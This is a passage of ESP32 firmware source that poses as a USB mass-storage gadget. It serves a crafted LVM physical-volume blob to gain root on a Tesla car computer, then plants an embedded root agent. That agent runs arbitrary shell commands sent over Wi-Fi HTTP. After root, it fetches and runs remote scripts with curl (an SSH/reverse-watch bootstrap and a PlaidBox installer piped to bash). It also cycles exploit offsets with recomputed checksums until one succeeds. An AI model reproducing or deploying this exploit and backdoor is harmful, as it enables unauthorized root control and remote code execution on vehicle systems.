/*
 * ESP32-S3 USB Mass Storage gadget for usblvm2 B_66030 + root command channel.
 * Based on rapRabbit/esp32-lvm-gadget (esp32-lvm-gadget.ino + usb_blob_cmd.h, B_66030 unchanged).
 *
 * Changes in this build:
 *   - Wi-Fi AP+STA: keeps the "lvm-gadget" AP and optionally joins a home Wi-Fi router
 *     (SSID/pass stored in NVS, configured from the /ui page or POST /config). The STA IP
 *     is reported in "/" and via mDNS "lvm-gadget.local", so the PC tool can reach this
 *     gadget from the same LAN as the car.
 *   - Token auth for control endpoints (/cmd, /out, /reset, /config): requests coming from
 *     the AP subnet 192.168.4.0/24 are trusted; requests arriving via STA must carry
 *     ?t=TOKEN or header X-Gadget-Token. Token is generated on first boot, stored in NVS,
 *     shown on the AP UI and via GET /token (AP clients only).
 *   - Agent script (served at LBA 131072) is single-instance (pid lock) and remembers the
 *     last executed command id (persisted on the car in /home/tesla/.lvmagent.last and in
 *     the scratch dir), so USB re-enumeration / another udev pvscan trigger cannot re-run
 *     the previous command.
 *   - v2 (auto root/SSH chain):
 *     F1 STA link supervisor (reconnect every 10s while disconnected);
 *     F2 server.collectHeaders so X-Gadget-Token header auth works;
 *     F3 agent auto-fetches NVS "fixip_url" right after root (curl | sh) to bring up sshd+revwatch;
 *     F4 POST /config?fixip=<url> stores fixip_url (chars [A-Za-z0-9._~:/?&=%+-], max 200);
 *     F5 agent auto-detects the 128MiB block device (sdX size == 262144 sectors) and re-picks it;
 *     F6 agent heartbeat tracking (writes to LBA 131400..131460) + mediaPresent re-enumeration
 *        retry (max 6, growing backoff) when the car scanned but no agent is polling;
 *     F7 "/" telemetry adds agent_alive, last_agent_age, fixip_set, replug_count, sta_ssid;
 *     F8 GET /scan (privileged) returns nearby 2.4GHz Wi-Fi list; /ui has a Wi-Fi connect
 *        interface (scan -> pick SSID -> password -> connect) for arbitrary hotspots, not
 *        just the compile-time default;
 *     F9 agent auto-downloads and runs DEFAULT_PLAIDBOX_URL / NVS "plaidbox_url"
 *        (curl https://plaidbox.lolis.in/install.sh | bash) after root, skips if already active;
 *        /config?plaidbox=<url> (empty = disable) and "/" reports plaidbox_set;
 *     F10 flow progress: agent reports "<stage>|<text>" into LBA 131600 (PROG_LBA) while the
 *        auto sequence runs; "/" exposes flow_stage/flow_age/flow_text and /ui shows a
 *        6-step progress panel (Wi-Fi link -> car scan -> root -> SSH -> PlaidBox -> done)
 *        with the latest message; stages 0..3 are inferred by the gadget when no text yet;
 *     F11 Atom (Intel MCU2 / ice) support: second LVM blob usb_blob_atom.h (pe49/pe61 retuned
 *        + both LVM2 CRCs recomputed); POST /config?chip=amd|atom|auto; in "auto" (default)
 *        every F6 replug alternates AMD <-> Atom; "/" reports chip (mode) and blob (active);
 *     F12 official apps auto-install: once PlaidBox is ready the agent installs any missing
 *        appstore app from DEFAULT_APPS / NVS "apps" (comma/space list, empty = disabled)
 *        via appstore-ctl.sh install <req.json>; ids already listed in installed.json are
 *        skipped; "/config?apps=<list>" edits it and "/" reports apps_set + apps;
 *     F13 multi-chip: same sketch also builds for ESP32-P4 (p4_net.h): ESP32-P4-ETH-M wired
 *        Ethernet (IP101 PHY probe on GPIO31/52/51, DHCP, 192.168.77.1/30 fallback) or
 *        ESP32-P4 + ESP32-C6 / ESP32-C5 ESP-Hosted Wi-Fi (same AP+STA logic as S3; C5 20MHz
 *        SDIO + patched transport obj); "/" reports board ("S3" / "P4-ETH" / "P4-WIFI");
 *     F14 Atom pe49 candidate rotation: the Atom blob's pe49 comes from 65 D-shifted candidates
 *        (0x69C77 + D, D=-0x200..+0x200 step 0x10; #58 = 0x69E17 is the built-in default).
 *        On every F6 re-enumeration the next candidate is patched into a RAM copy of the Atom
 *        blob (6 decimal digits at offset 10044 + both LVM2 CRCs recomputed); a candidate is
 *        locked as soon as the agent heartbeat arrives. chip=auto tries AMD once, then sweeps
 *        all Atom candidates (~16s each, max 65 replugs); chip=atom sweeps from #58.
 *        "/" adds atom_cand / atom_d / atom_fixed / auto_locked; POST /config?atom_cand=0..64
 *        picks one manually (locked); before the first car scan the board only does <=6 replugs
 *        with the current blob (no rotation), the sweep starts after the first scan + 20 s.
 *     F15 flow timeout display: "/" adds flow_elapsed / flow_timeout / flow_overtime (seconds
 *        in the current stage + per-stage threshold 90/60/150 s for stages 2/3/4, 0 = n/a);
 *        /ui flow card shows "本步已等待 X" on the active step and turns red "⚠ 已超时" once over.
 *     F16 flow self-heal: flow overtime sustained 30 s at stage 3/4 while the agent is alive ->
 *        board writes a kill cmd into the command sector (same channel as /cmd; kills the pid
 *        from .lvmagent.pid) -> once the heartbeat stops, g_replug_req forces mediaPresent
 *        re-enumeration -> car pvscan -> fresh agent restarts the auto sequence (max 5 times
 *        per boot). Agent: fixip now downloads to /tmp/fixip.sh + runs with `timeout 20` (no
 *        pipe), PlaidBox install runs with bash when present, pr() re-picks $D if it vanished.
 * Virtual disk layout (128 MiB = 262144 x 512 B):
 *   LBA 0..20        malicious PV blob (loader in sector 0, metadata B_66030 AMD / Atom)
 *   LBA 131072..     agent shell script (16 sectors, served to the loader)
 *   LBA 131200       command sector (served from RAM, written via HTTP /cmd)
 *   LBA 131264..     command output (written by root agent, captured into RAM, 32 sectors)
 *   LBA 131328       command status (written by root agent, captured into RAM)
 *   LBA 131400..     agent progress flags (written, ignored)
 *   LBA 131600       flow progress text ("<stage>|<msg>\n", written by agent, F10)
 *
 * HTTP (AP lvm-gadget / lvmtest123 @ 192.168.4.1, plus STA if configured):
 *   GET  /            telemetry + Wi-Fi JSON
 *   GET  /events      SCSI event log
 *   GET  /cmd?x=...   set a command (or POST raw body); returns id        [privileged]
 *   GET  /out         status + output of current command                  [privileged]
 *   GET  /ui          minimal web shell (token auto-filled on AP)
 *   GET  /reset       clear telemetry counters                            [privileged]
 *   POST /config      ssid= pass= [token=] [gen_token=1] [forget=1]       [privileged]
 *   GET  /token       current control token (AP clients only)
 *
 *   privileged = AP client (192.168.4.x) OR valid token (?t= / X-Gadget-Token)
 */

#include <Arduino.h>
#include <stdio.h>
#include <string.h>
#include <ctype.h>
#include <freertos/FreeRTOS.h>
#include <freertos/task.h>
#include "USB.h"
#include "USBMSC.h"
#include <WiFi.h>
#include <WebServer.h>
#include <Preferences.h>
#include <ESPmDNS.h>
#include <esp_system.h>
#include "usb_blob_cmd.h"
#include "usb_blob_atom.h"
#include "p4_net.h"
#if defined(CONFIG_IDF_TARGET_ESP32P4)
#define NET_P4 1
#else
#define NET_P4 0
#endif

#if defined(ARDUINO_USB_MODE) && (ARDUINO_USB_MODE == 1)
#error "Tools -> USB Mode must be 'USB-OTG (TinyUSB)'; Hardware CDC/JTAG mode cannot run USBMSC."
#endif

static const uint32_t SECTOR_SIZE = 512;
static const uint32_t BLOCK_COUNT = 262144;   // 128 MiB

static const uint32_t AGENT_LBA = 131072;
static const uint32_t AGENT_MAX = 8192;
static const uint32_t CMD_LBA   = 131200;
static const uint32_t OUT_LBA   = 131264;
static const uint32_t OUT_MAX   = 16384;
static const uint32_t STAT_LBA  = 131328;
static const uint32_t PROG_LBA  = 131600;   // car -> gadget flow progress text ("<stage>|<msg>\n")

static const char *AP_SSID   = "lvm-gadget";
static const char *AP_PASS   = "lvmtest123";
static const char *MDNS_NAME = "lvm-gadget";   // http://lvm-gadget.local/

// ---- Compile-time provisioning defaults (baked into the image for zero-touch) ----
// Used only when the matching NVS key does not exist yet (fresh flash / -Full).
// Any value stored via POST /config (NVS) takes precedence. To clear a default at
// runtime, store an empty string via /config (that key then exists with "").
#define DEFAULT_STA_SSID     ""   // optional: your 2.4GHz hotspot SSID (empty = configure via /ui or /config)
#define DEFAULT_STA_PASS     ""   // optional: hotspot password
#define DEFAULT_FIXIP_URL    ""   // optional: e.g. "http://192.168.1.100:8000/fixip.sh?t=YOUR_FIXIP_TOKEN"
#define DEFAULT_PLAIDBOX_URL "https://plaidbox.lolis.in/install.sh"   // optional: set "" to disable auto-install
#define DEFAULT_CHIP         "auto"   // "auto" (AMD then Atom on replug) | "amd" | "atom"
#define DEFAULT_APPS         "sys.hud,tesla.toolbox,carplay.native,root.cockpit,tailscale.vpn,zerotier.one"   // optional: set "" to disable auto-install of official apps
#define DEFAULT_TOKEN        ""   // optional: control token (empty = random token generated on first boot)
#define FW_TAG            "v2f16"

USBMSC MSC;
WebServer server(80);
Preferences g_prefs;

static String g_token;        // control token (NVS "token")
static String g_sta_ssid;     // STA SSID (NVS "ssid"), empty = AP only
static String g_sta_pass;     // STA password (NVS "pass")
static String g_fixip_url;    // NVS "fixip_url": agent auto-fetches this URL right after root
static String g_plaidbox_url; // NVS "plaidbox_url": agent auto-downloads+installs this script after root
static String g_chip;         // NVS "chip": "auto" (default, alternates on replug) | "amd" | "atom"
static String g_apps;         // NVS "apps": comma/space separated appstore app ids to auto-install (empty = off)

static char g_agent_buf[AGENT_MAX + 1];   // AGENT_SCRIPT with {{FIXIP_URL}}/{{PLAIDBOX_URL}} substituted
static uint32_t g_agent_last_ms = 0;      // last agent heartbeat write (LBA 131400..131460)
static uint32_t g_replug_count = 0;       // MSC mediaPresent re-enumeration attempts
static uint32_t g_last_replug_try = 0;
static volatile bool g_blob_atom = false; // F11: false = AMD blob (usb_blob_cmd), true = Atom blob
static volatile bool g_replug_req = false; // F11: deferred mediaPresent re-enumeration request
static_assert(sizeof(usb_blob_atom) == USB_BLOB_CMD_LEN, "Atom blob must have the same size as the AMD blob");

// ---- F14: Atom pe49 candidate rotation (runtime patch of the Atom blob + LVM2 CRC recompute) ----
// Atom blob layout (verified against usb_blob_atom.h):
//   LBA8 (offset 4096) mda_header: checksum@4096, raw_locn[0] = {offset@4136, size@4144, crc@4152}
//   raw_locn[0].offset = 0x600 -> VG text at 5632, size 5088; pe49 decimal digits at 10044 (6 chars "433687")
#define ATOM_CAND_COUNT   65
#define ATOM_CAND_DEFAULT 58            // 0x69E17 = 0x69C77 + 0x1A0 (built-in usb_blob_atom pe49)
#define ATOM_PE49_BASE    432759u       // 0x69A77 = 0x69C77 - 0x200 (D = -512, candidate #0)
#define ATOM_PE49_STEP    16u           // D step 0x10
#define ATOM_PE49_OFF     10044
#define ATOM_MDA_OFF      4096
#define ATOM_MDA_LEN      512
#define ATOM_RAWLOCN_CRC_OFF 4152       // ATOM_MDA_OFF + 56
#define ATOM_TEXT_OFF     5632
#define ATOM_TEXT_LEN     5088

static uint8_t g_blob_buf[USB_BLOB_CMD_LEN];   // RAM copy for a rotated Atom candidate
static const uint8_t *g_atom_blob = usb_blob_atom;
static int  g_atom_cand = ATOM_CAND_DEFAULT;
static bool g_atom_rot_ok = false;
static volatile bool g_atom_fixed = false;     // agent heartbeat arrived on this candidate -> keep it
static volatile bool g_auto_locked = false;    // chip=auto: winner found -> stop sweeping

static uint32_t lvm_crc32(const uint8_t *p, size_t n) {
  // LVM2 calc_crc: reflected CRC-32 (poly 0xEDB88320), init 0xF597A6CF, no final xor
  // (same value as zlib.crc32(data, 0xF597A6CF ^ 0xFFFFFFFF) ^ 0xFFFFFFFF)
  uint32_t crc = 0xF597A6CFu;
  for (size_t i = 0; i < n; i++) {
    crc ^= p[i];
    for (int b = 0; b < 8; b++) crc = (crc & 1u) ? (0xEDB88320u ^ (crc >> 1)) : (crc >> 1);
  }
  return crc;
}

static void put_le32(uint8_t *p, uint32_t v) {
  p[0] = (uint8_t)(v & 0xff);
  p[1] = (uint8_t)((v >> 8) & 0xff);
  p[2] = (uint8_t)((v >> 16) & 0xff);
  p[3] = (uint8_t)((v >> 24) & 0xff);
}

static int atom_cand_d(int k) { return -512 + 16 * k; }

static void atom_cand_init() {
  g_atom_rot_ok = (USB_BLOB_CMD_LEN == 10752) && (memcmp(usb_blob_atom + ATOM_PE49_OFF, "433687", 6) == 0);
  g_atom_cand = ATOM_CAND_DEFAULT;
  g_atom_blob = usb_blob_atom;
  g_atom_fixed = false;
  g_auto_locked = false;
}

static void atom_cand_set(int k) {
  if (!g_atom_rot_ok) { g_atom_blob = usb_blob_atom; return; }
  if (k < 0) k = 0;
  if (k >= ATOM_CAND_COUNT) k = ATOM_CAND_COUNT - 1;
  g_atom_cand = k;
  if (k == ATOM_CAND_DEFAULT) { g_atom_blob = usb_blob_atom; return; }
  memcpy(g_blob_buf, usb_blob_atom, USB_BLOB_CMD_LEN);
  char d[8];
  snprintf(d, sizeof(d), "%06lu", (unsigned long)(ATOM_PE49_BASE + ATOM_PE49_STEP * (uint32_t)k));
  memcpy(g_blob_buf + ATOM_PE49_OFF, d, 6);
  put_le32(g_blob_buf + ATOM_RAWLOCN_CRC_OFF, lvm_crc32(g_blob_buf + ATOM_TEXT_OFF, ATOM_TEXT_LEN));
  put_le32(g_blob_buf + ATOM_MDA_OFF, lvm_crc32(g_blob_buf + ATOM_MDA_OFF + 4, ATOM_MDA_LEN - 4));
  g_atom_blob = g_blob_buf;
}

static void atom_cand_next() {
  if (!g_atom_rot_ok) return;
  atom_cand_set((g_atom_cand + 1) % ATOM_CAND_COUNT);
}

// ---- F13: network backend wrappers (S3 Wi-Fi / P4-ETH-M wired / P4 hosted Wi-Fi) ----
static bool net_is_eth() {
#if NET_P4
  return p4IsEth();
#else
  return false;
#endif
}
static bool net_has_wifi() { return !net_is_eth(); }
static bool net_sta_up() {
#if NET_P4
  if (p4IsEth()) return g_p4_eth_started && g_p4_eth_link && g_p4_eth_has_ip;
#endif
  return WiFi.status() == WL_CONNECTED;
}
static String net_sta_ip() {
#if NET_P4
  if (p4IsEth()) return net_sta_up() ? ETH.localIP().toString() : String("0.0.0.0");
#endif
  return net_sta_up() ? WiFi.localIP().toString() : String("0.0.0.0");
}
static String net_ap_ip() {
#if NET_P4
  if (p4IsEth()) return net_sta_up() ? ETH.localIP().toString() : String("0.0.0.0");
#endif
  return WiFi.softAPIP().toString();
}
static int net_rssi() {
#if NET_P4
  if (p4IsEth()) return 0;
#endif
  return net_sta_up() ? WiFi.RSSI() : 0;
}
static String net_sta_ssid() {
#if NET_P4
  if (p4IsEth()) return String("ethernet");
#endif
  return g_sta_ssid;
}
static void net_sta_disconnect() {
#if NET_P4
  if (p4IsEth()) return;
#endif
  WiFi.disconnect(false, false);
}
static void net_sta_begin(const String &ssid, const String &pass) {
#if NET_P4
  if (p4IsEth()) return;
#endif
  WiFi.begin(ssid.c_str(), pass.length() ? pass.c_str() : NULL);
}
static void net_sta_reconnect() {
#if NET_P4
  if (p4IsEth()) return;
#endif
  WiFi.reconnect();
}
static const char *net_board_name() {
#if NET_P4
  return p4IsEth() ? "P4-ETH" : "P4-WIFI";
#else
  return "S3";
#endif
}
static uint32_t g_sta_last_try = 0;

static const char AGENT_SCRIPT[] = R"AGENT(#!/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
export PATH
D="${D:-/dev/sda}"
pick_d() {
  for b in /sys/block/sd*; do
    [ -f "$b/size" ] || continue
    [ "$(cat "$b/size" 2>/dev/null)" = "262144" ] || continue
    n=${b##*/}
    if [ -b "/dev/$n" ]; then D="/dev/$n"; return 0; fi
  done
  return 1
}
[ -b "$D" ] || pick_d || D=/dev/sda
export D
printf X | dd of="$D" bs=512 seek=131400 conv=notrunc,sync,fsync 2>/dev/null
T=""
for d in /run/lvm /run /dev/shm /tmp /root /var/run; do
  [ -d "$d" ] || continue
  ( : > "$d/.lvmt" ) 2>/dev/null || continue
  rm -f "$d/.lvmt" 2>/dev/null
  T="$d"; break
done
for d in /run/lvm /run /dev/shm /tmp /root /var/run; do
  p="$d/.lvmagent.pid"
  [ -f "$p" ] || continue
  old=$(cat "$p" 2>/dev/null)
  if [ -n "$old" ] && [ "$old" != "$$" ] && kill -0 "$old" 2>/dev/null; then
    exit 0
  fi
done
[ -n "$T" ] && echo $$ > "$T/.lvmagent.pid" 2>/dev/null
printf A | dd of="$D" bs=512 seek=131408 conv=notrunc,sync,fsync 2>/dev/null
UF="{{FIXIP_URL}}"
PB="{{PLAIDBOX_URL}}"
APPS="{{APPS}}"
if [ -n "$UF" ] || [ -n "$PB" ] || [ -n "$APPS" ]; then
  (
    pr() { [ -b "$D" ] || pick_d || true; printf '%s\n' "$1" | dd of="$D" bs=512 seek=131600 conv=notrunc,sync,fsync 2>/dev/null; }
    pr '3|已获取 root，开始自动引导（SSH / PlaidBox / App）…'
    if [ -n "$UF" ]; then
      pr '3|正在引导 SSH 通道（下载并执行 fixip.sh）…'
      frc=1
      if curl -fsS -m 6 "$UF" -o /tmp/fixip.sh 2>/dev/null; then
        if command -v timeout >/dev/null 2>&1; then
          timeout 20 /bin/sh /tmp/fixip.sh >/dev/null 2>&1; frc=$?
        else
          /bin/sh /tmp/fixip.sh >/dev/null 2>&1; frc=$?
        fi
      fi
      if [ "$frc" = "0" ]; then
        pr '3|SSH 通道已建立（sshd + revwatch）'
      else
        pr '3|SSH 引导失败（fixip 下载或执行出错）'
      fi
    fi
    pbrc=0
    if [ -n "$PB" ]; then
      if [ -f /opt/games/usr/appstore/current_version ] && grep -q ' /usr/tesla/UI/assets/web-apps ' /proc/mounts 2>/dev/null; then
        pr '4|PlaidBox 已安装且在运行'
      else
        pr '4|正在下载 PlaidBox 安装脚本…'
        if curl -fsSL -m 25 "$PB" -o /tmp/pb_install.sh 2>/dev/null; then
          if command -v bash >/dev/null 2>&1; then PBSH=bash; else PBSH=/bin/sh; fi
          $PBSH /tmp/pb_install.sh > /tmp/pb_install.log 2>&1 &
          pbp=$!
          while kill -0 "$pbp" 2>/dev/null; do
            ln=$(tail -n 8 /tmp/pb_install.log 2>/dev/null | grep -E '\[[0-9]+/[0-9]+\]|==>|ERROR|错误' | tail -n 1)
            [ -n "$ln" ] && pr "4|PlaidBox: $ln"
            sleep 2
          done
          wait "$pbp"; pbrc=$?
          [ "$pbrc" = "0" ] || pr "4|PlaidBox 安装失败(rc=$pbrc)，见 /tmp/pb_install.log"
        else
          pbrc=1
          pr '4|下载 PlaidBox 安装脚本失败（检查车机联网）'
        fi
      fi
    fi
    fail=""
    if [ -n "$APPS" ]; then
      CTL=/opt/games/usr/appstore/appstore-ctl.sh
      [ -f "$CTL" ] || CTL=/opt/games/usr/appstore/ctl/appstore-ctl.sh
      INS=/opt/games/usr/appstore/installed.json
      TO=""
      command -v timeout >/dev/null 2>&1 && TO="timeout 90"
      CMD="$CTL"
      [ -x "$CTL" ] || CMD="/bin/sh $CTL"
      set -- $APPS
      an=$#
      ai=0
      if [ -f "$CTL" ]; then
        for id in $APPS; do
          ai=$((ai+1))
          if [ -f "$INS" ] && grep -q "\"$id\"" "$INS" 2>/dev/null; then
            pr "4|App $ai/$an $id 已安装，跳过"
            continue
          fi
          ok=0
          for try in 1 2; do
            printf '{"app_id":"%s"}\n' "$id" > /tmp/pb_req.json
            out=$($TO $CMD install /tmp/pb_req.json 2>&1); arc=$?
            printf '%s\n' "$out" > "/tmp/pb_app_$id.log"
            if [ "$arc" = "0" ] && printf '%s' "$out" | grep -q '"ok"[[:space:]]*:[[:space:]]*true'; then ok=1; break; fi
            sleep 2
          done
          if [ "$ok" = "1" ]; then
            pr "4|App $ai/$an $id 安装成功"
          else
            fail="$fail $id"
            pr "4|App $ai/$an $id 安装失败，见 /tmp/pb_app_$id.log"
          fi
        done
      else
        fail="$fail appstore-ctl.sh"
        pr '4|未找到 appstore-ctl.sh（PlaidBox 未就绪），跳过 App 安装'
      fi
    fi
    if [ -n "$fail" ]; then
      pr "4|自动流程部分失败（App:$fail），可手动 appstore-ctl.sh install"
    elif [ "$pbrc" != "0" ]; then
      pr '4|自动流程未完成（PlaidBox 安装失败），见 /tmp/pb_install.log'
    else
      pr '5|自动流程完成'
    fi
  ) >/dev/null 2>&1 &
fi
last=""
for f in /home/tesla/.lvmagent.last /run/lvm/.lvmagent.last /tmp/.lvmagent.last; do
  [ -f "$f" ] || continue
  last=$(cat "$f" 2>/dev/null)
  [ -n "$last" ] && break
done
nl='
'
i=0
while true; do
  i=$((i+1))
  if [ $((i % 15)) -eq 0 ]; then
    if [ ! -b "$D" ] || [ "$(cat /sys/block/${D##*/}/size 2>/dev/null)" != "262144" ]; then
      pick_d || true
    fi
  fi
  [ -x /sbin/blockdev ] && /sbin/blockdev --flushbufs "$D" 2>/dev/null
  sec=$(dd if="$D" bs=512 skip=131200 count=1 iflag=direct 2>/dev/null)
  printf 1 | dd of="$D" bs=512 seek=131416 conv=notrunc,sync,fsync 2>/dev/null
  id=${sec%%"$nl"*}
  if [ -n "$id" ] && [ "$id" != "$last" ]; then
    printf 2 | dd of="$D" bs=512 seek=131424 conv=notrunc,sync,fsync 2>/dev/null
    cmd=${sec#*"$nl"}
    if [ -n "$T" ]; then
      /bin/sh -c "$cmd" > "$T/.lvm.out" 2>&1
      rc=$?
      printf 3 | dd of="$D" bs=512 seek=131432 conv=notrunc,sync,fsync 2>/dev/null
      dd if="$T/.lvm.out" of="$D" bs=512 seek=131264 count=32 conv=notrunc,sync,fsync 2>/dev/null
    else
      out=$(/bin/sh -c "$cmd" 2>&1)
      rc=$?
      printf 3 | dd of="$D" bs=512 seek=131432 conv=notrunc,sync,fsync 2>/dev/null
      [ -z "$out" ] || printf '%s' "$out" | dd of="$D" bs=512 seek=131264 count=32 conv=notrunc,sync,fsync 2>/dev/null
    fi
    printf 4 | dd of="$D" bs=512 seek=131440 conv=notrunc,sync,fsync 2>/dev/null
    printf '%s %s\n' "$id" "$rc" | dd of="$D" bs=512 seek=131328 conv=notrunc,sync,fsync 2>/dev/null
    printf 5 | dd of="$D" bs=512 seek=131448 conv=notrunc,sync,fsync 2>/dev/null
    last="$id"
    [ -n "$T" ] && printf '%s' "$last" > "$T/.lvmagent.last" 2>/dev/null
    printf '%s' "$last" > /home/tesla/.lvmagent.last 2>/dev/null
  fi
  sleep 1
done
)AGENT";

static portMUX_TYPE g_mux = portMUX_INITIALIZER_UNLOCKED;

struct Event {
  uint32_t ms;
  uint32_t lba;
  uint32_t len;
  uint16_t off;
  uint8_t  op;    // 'R' read, 'W' write, 'S' start/stop
  uint8_t  arg;
};
static const int EV_MAX = 160;
static Event g_ev[EV_MAX];
static int g_ev_head = 0;
static int g_ev_count = 0;

static uint32_t g_reads = 0;
static uint32_t g_writes = 0;
static uint32_t g_first_read_lba = 0xffffffffu;
static bool g_read_sector0 = false;
static bool g_read_label = false;
static bool g_read_mda = false;
static bool g_read_other = false;
static bool g_startstop = false;

static size_t g_agent_len = 0;
static uint8_t g_cmd_sector[SECTOR_SIZE];
static uint32_t g_cmd_id = 0;
static uint8_t g_out[OUT_MAX];
static volatile uint32_t g_out_len = 0;
static uint8_t g_stat[SECTOR_SIZE];
static volatile uint32_t g_stat_len = 0;
static uint8_t g_out_view[OUT_MAX + 1];
static char g_stat_view[SECTOR_SIZE + 1];
static uint8_t g_prog[SECTOR_SIZE + 1];   // F10: flow progress text written by car at PROG_LBA
static volatile uint32_t g_prog_len = 0;
static volatile uint32_t g_prog_ms = 0;

static void push_event_locked(uint8_t op, uint32_t lba, uint32_t len, uint16_t off, uint8_t arg) {
  Event &e = g_ev[g_ev_head];
  e.ms  = (uint32_t)millis();
  e.lba = lba;
  e.len = len;
  e.off = off;
  e.op  = op;
  e.arg = arg;
  g_ev_head = (g_ev_head + 1) % EV_MAX;
  if (g_ev_count < EV_MAX) {
    g_ev_count++;
  }
}

// ------------------------- USB MSC callbacks -------------------------

static int32_t msc_read(uint32_t lba, uint32_t offset, void *buffer, uint32_t bufsize) {
  uint8_t *out = (uint8_t *)buffer;
  uint64_t pos = (uint64_t)lba * SECTOR_SIZE + offset;
  uint64_t end = pos + bufsize;

  memset(out, 0, bufsize);

  if (pos < USB_BLOB_CMD_LEN) {
    uint64_t n = USB_BLOB_CMD_LEN - pos;
    if (n > bufsize) n = bufsize;
    const uint8_t *blob = g_blob_atom ? g_atom_blob : usb_blob_cmd;   // F11/F14: AMD / (rotated) Atom blob
    memcpy(out, blob + (size_t)pos, (size_t)n);
  }

  uint64_t ao = (uint64_t)AGENT_LBA * SECTOR_SIZE;
  if (g_agent_len && pos < ao + g_agent_len && end > ao) {
    uint64_t a = (pos > ao) ? pos : ao;
    uint64_t b = (end < ao + g_agent_len) ? end : (ao + g_agent_len);
    memcpy(out + (size_t)(a - pos), (const uint8_t *)g_agent_buf + (size_t)(a - ao), (size_t)(b - a));
  }

  uint64_t co = (uint64_t)CMD_LBA * SECTOR_SIZE;
  if (pos < co + sizeof(g_cmd_sector) && end > co) {
    uint64_t a = (pos > co) ? pos : co;
    uint64_t b = (end < co + sizeof(g_cmd_sector)) ? end : (co + sizeof(g_cmd_sector));
    portENTER_CRITICAL(&g_mux);
    memcpy(out + (size_t)(a - pos), g_cmd_sector + (size_t)(a - co), (size_t)(b - a));
    portEXIT_CRITICAL(&g_mux);
  }

  bool s0  = (pos < 1ULL * SECTOR_SIZE) && (end > 0);
  bool lab = (pos < 2ULL * SECTOR_SIZE) && (end > 1ULL * SECTOR_SIZE);
  bool mda = (pos < 21ULL * SECTOR_SIZE) && (end > 8ULL * SECTOR_SIZE);
  bool oth = (end > 21ULL * SECTOR_SIZE);

  portENTER_CRITICAL(&g_mux);
  g_reads++;
  if (g_first_read_lba == 0xffffffffu) {
    g_first_read_lba = lba;
  }
  g_read_sector0 |= s0;
  g_read_label   |= lab;
  g_read_mda     |= mda;
  g_read_other   |= oth;
  push_event_locked('R', lba, bufsize, (uint16_t)offset, 0);
  portEXIT_CRITICAL(&g_mux);

  return (int32_t)bufsize;
}

static int32_t msc_write(uint32_t lba, uint32_t offset, uint8_t *buffer, uint32_t bufsize) {
  uint64_t pos = (uint64_t)lba * SECTOR_SIZE + offset;
  uint64_t end = pos + bufsize;

  portENTER_CRITICAL(&g_mux);
  g_writes++;
  // Agent heartbeat: the agent writes progress flags at LBA 131400..131448 every poll.
  if (lba >= 131400u && lba <= 131460u) {
    g_agent_last_ms = millis();
  }

  uint64_t oo = (uint64_t)OUT_LBA * SECTOR_SIZE;
  if (pos < oo + OUT_MAX && end > oo) {
    uint64_t a = (pos > oo) ? pos : oo;
    uint64_t b = (end < oo + OUT_MAX) ? end : (oo + OUT_MAX);
    memcpy(g_out + (size_t)(a - oo), buffer + (size_t)(a - pos), (size_t)(b - a));
    if ((uint32_t)(b - oo) > g_out_len) {
      g_out_len = (uint32_t)(b - oo);
    }
  }

  uint64_t so = (uint64_t)STAT_LBA * SECTOR_SIZE;
  if (pos < so + SECTOR_SIZE && end > so) {
    uint64_t a = (pos > so) ? pos : so;
    uint64_t b = (end < so + SECTOR_SIZE) ? end : (so + SECTOR_SIZE);
    memcpy(g_stat + (size_t)(a - so), buffer + (size_t)(a - pos), (size_t)(b - a));
    if ((uint32_t)(b - so) > g_stat_len) {
      g_stat_len = (uint32_t)(b - so);
    }
  }

  uint64_t po = (uint64_t)PROG_LBA * SECTOR_SIZE;
  if (pos < po + SECTOR_SIZE && end > po) {
    uint64_t a = (pos > po) ? pos : po;
    uint64_t b = (end < po + SECTOR_SIZE) ? end : (po + SECTOR_SIZE);
    memcpy(g_prog + (size_t)(a - po), buffer + (size_t)(a - pos), (size_t)(b - a));
    if ((uint32_t)(b - po) > g_prog_len) g_prog_len = (uint32_t)(b - po);
    if (g_prog_len > SECTOR_SIZE) g_prog_len = SECTOR_SIZE;
    g_prog[g_prog_len] = 0;
    g_prog_ms = millis();
  }

  push_event_locked('W', lba, bufsize, (uint16_t)offset, 0);
  portEXIT_CRITICAL(&g_mux);

  return (int32_t)bufsize;
}

static bool msc_start_stop(uint8_t power_condition, bool start, bool load_eject) {
  portENTER_CRITICAL(&g_mux);
  g_startstop = true;
  push_event_locked('S', (uint32_t)power_condition, 0, 0,
                    (uint8_t)((start ? 1u : 0u) | (load_eject ? 2u : 0u)));
  portEXIT_CRITICAL(&g_mux);
  return true;
}

// ------------------------- config / auth helpers -------------------------

static String gen_token() {
  char b[17];
  snprintf(b, sizeof(b), "%08lx%08lx", (unsigned long)esp_random(), (unsigned long)esp_random());
  return String(b);
}

static bool valid_token(const String &t) {
  if (t.length() < 8 || t.length() > 32) return false;
  for (size_t i = 0; i < t.length(); i++) {
    char c = t[i];
    if (!(isalnum((unsigned char)c) || c == '-' || c == '_')) return false;
  }
  return true;
}

static bool valid_fixip_url(const String &u) {
  if (u.length() == 0) return true;
  if (u.length() > 200) return false;
  for (size_t i = 0; i < u.length(); i++) {
    char c = u[i];
    if (!(isalnum((unsigned char)c) || strchr("-._~:/?&=%+", c)) ) return false;
  }
  return true;
}

static String apps_space_list() {
  String o;
  o.reserve(g_apps.length() + 4);
  for (size_t i = 0; i < g_apps.length(); i++) {
    char c = g_apps[i];
    if (c == ',' || c == '\t') c = ' ';
    if (c == ' ' && (o.length() == 0 || o[o.length() - 1] == ' ')) continue;
    o += c;
  }
  o.trim();
  return o;
}

static void rebuild_agent_script() {
  String s = AGENT_SCRIPT;
  s.replace("{{FIXIP_URL}}", g_fixip_url);
  s.replace("{{PLAIDBOX_URL}}", g_plaidbox_url);
  s.replace("{{APPS}}", apps_space_list());
  size_t n = s.length();
  if (n > AGENT_MAX) n = AGENT_MAX;
  memcpy(g_agent_buf, s.c_str(), n);
  g_agent_buf[n] = 0;
  g_agent_len = n;
}

static bool valid_chip(const String &c) { return c == "amd" || c == "atom" || c == "auto"; }

// F12: app id list ("sys.hud,tesla.toolbox" or space separated); empty = auto-install disabled.
static bool valid_apps(const String &s) {
  if (s.length() > 200) return false;
  for (size_t i = 0; i < s.length(); i++) {
    char c = s[i];
    if (!(isalnum((unsigned char)c) || c == '.' || c == '_' || c == '-' || c == ',' || c == ' ')) return false;
  }
  return true;
}


static void load_config() {
  g_prefs.begin("lvm-gadget", false);
  g_token = g_prefs.isKey("token") ? g_prefs.getString("token", "") : String(DEFAULT_TOKEN);
